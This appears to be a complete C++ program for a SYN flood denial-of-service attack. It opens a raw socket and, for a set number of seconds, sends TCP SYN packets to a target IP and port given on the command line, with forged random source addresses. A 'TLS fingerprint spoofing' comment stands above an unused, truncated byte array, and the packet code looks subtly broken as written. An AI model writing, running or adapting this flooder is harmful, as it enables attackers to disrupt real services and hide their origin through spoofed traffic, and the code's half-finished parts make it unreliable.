#include <iostream>
#include <cstring>
#include <cstdlib>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <ctime>
#include <random>
#include <vector>
#include <string>

// TLS FINGERPRINT SPOOFING (Chrome 120+ Signature)
const uint8_t TLS_CLIENT_HELLO[] = {
    0x16, 0x03, 0x01, 0x02, 0x00, 0x01, 0x00, 0x01, 0xfc, 0x03, 0x03,
    // Random bytes will be inserted here at runtime
};

std::string get_random_ip() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> d(1, 254);
    return std::to_string(d(gen)) + "." + std::to_string(d(gen)) + "." + 
           std::to_string(d(gen)) + "." + std::to_string(d(gen));
}

void syn_flood(const char* ip, int port, int duration) {
    int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sockfd < 0) { perror("Socket"); exit(1); }
    
    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_port = htons(port);
    inet_pton(AF_INET, ip, &dest.sin_addr);
    
    char packet[60];
    time_t start = time(nullptr);
    
    while(time(nullptr) - start < duration) {
        std::string src = get_random_ip();
        
        struct iphdr* iph = (struct iphdr*)packet;
        memset(packet, 0, 60);
        iph->ihl = 5; iph->version = 4; iph->tos = 0;
        iph->tot_len = htons(40); iph->id = htons(rand());
        iph->frag_off = 0; iph->ttl = 64; iph->protocol = IPPROTO_TCP;
        iph->check = 0;
        inet_pton(AF_INET, src.c_str(), &iph->saddr);
        inet_pton(AF_INET, ip, &iph->daddr);
        
        struct tcphdr* tcph = (struct tcphdr*)(packet + sizeof(struct iphdr));
        tcph->source = htons(rand() % 64511 + 1024);
        tcph->dest = htons(port);
        tcph->seq = 0; tcph->ack_seq = 0;
        tcph->doff = 5; tcph->syn = 1;
        tcph->window = htons(8192);
        tcph->check = 0; tcph->urg_ptr = 0;
        
        sendto(sockfd, packet, 40, 0, (struct sockaddr*)&dest, sizeof(dest));
    }
    close(sockfd);
}

int main(int argc, char* argv[]) {
    if(argc < 4) { std::cerr << "Usage: " << argv[0] << " <IP> <PORT> <DURATION>\n"; return 1; }
    syn_flood(argv[1], atoi(argv[2]), atoi(argv[3]));
    return 0;
}
